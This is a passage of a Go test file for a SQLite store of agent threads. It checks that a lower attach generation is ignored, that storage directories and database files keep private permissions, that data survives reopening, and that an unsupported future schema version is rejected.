			RunnerLogID: ptr("log-abc"),
			UpdatedAt:   200,
		},
	})
	require.NoError(t, err)
	// Lower AttachGen must be ignored.
	_, err = s.CommitBatch(ctx, "t1", store.Batch{
		ThreadPatch: &store.ThreadPatch{
			AttachGen: ptr(int64(2)),
			UpdatedAt: 201,
		},
	})
	require.NoError(t, err)
	th, err := s.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, agent.PhaseLaunching, th.Phase)
	require.True(t, th.Offline)
	require.Equal(t, "approval", th.PendingKind)
	require.Equal(t, "Running tests...", th.LastLine)
	require.Equal(t, int64(5), th.AttachGen)
	require.Equal(t, "log-abc", th.RunnerLogID)
}

// TestPrivateStoragePreconditionAndSchemaVersion verifies SHOULD 1 & SHOULD 2:
//   - Existing directory with loose permissions (0755) is rejected at open.
//   - Valid 0700 directory opens cleanly; DB and WAL/SHM sidecar files have no
//     group/other permission bits.
//   - Reopening an upgraded DB preserves data; future user_version is rejected.
func TestPrivateStoragePreconditionAndSchemaVersion(t *testing.T) {
	// Existing directory with mode 0755 must fail OpenSQLite.
	looseDir := filepath.Join(t.TempDir(), "loose")
	require.NoError(t, os.MkdirAll(looseDir, 0o755))
	require.NoError(t, os.Chmod(looseDir, 0o755))
	_, err := store.OpenSQLite(filepath.Join(looseDir, "papaya.db"))
	require.Error(t, err)
	require.Contains(t, err.Error(), "0700")

	// Existing directory with mode 0700 succeeds and protects DB + sidecars.
	privDir := filepath.Join(t.TempDir(), "priv")
	require.NoError(t, os.MkdirAll(privDir, 0o700))
	require.NoError(t, os.Chmod(privDir, 0o700))
	dbPath := filepath.Join(privDir, "papaya.db")
	s, err := store.OpenSQLite(dbPath)
	require.NoError(t, err)
	require.NoError(t, s.CreateThread(ctx, agent.Thread{ID: "t1", Owner: "alice", Machine: "m1"}))

	for _, p := range []string{dbPath, dbPath + "-wal", dbPath + "-shm"} {
		info, statErr := os.Lstat(p)
		if os.IsNotExist(statErr) {
			continue
		}
		require.NoError(t, statErr)
		require.Equal(t, os.FileMode(0), info.Mode().Perm()&0o077, "file %s must not be accessible to group/others (mode %04o)", p, info.Mode().Perm())
	}
	require.NoError(t, s.Close())

	// Open-after-upgrade: reopening baseline v1 DB succeeds and keeps data.
	s2, err := store.OpenSQLite(dbPath)
	require.NoError(t, err)
	th, err := s2.GetThread(ctx, "t1")
	require.NoError(t, err)
	require.Equal(t, "t1", th.ID)
	require.NoError(t, s2.Close())

	// Incompatible future schema version must be rejected.
	rawDB, err := sql.Open("sqlite", "file:"+dbPath)
	require.NoError(t, err)
	_, err = rawDB.Exec("PRAGMA user_version = 99")
	require.NoError(t, err)
	require.NoError(t, rawDB.Close())

	_, err = store.OpenSQLite(dbPath)
	require.Error(t, err)
	require.Contains(t, err.Error(), "unsupported schema version 99")
}
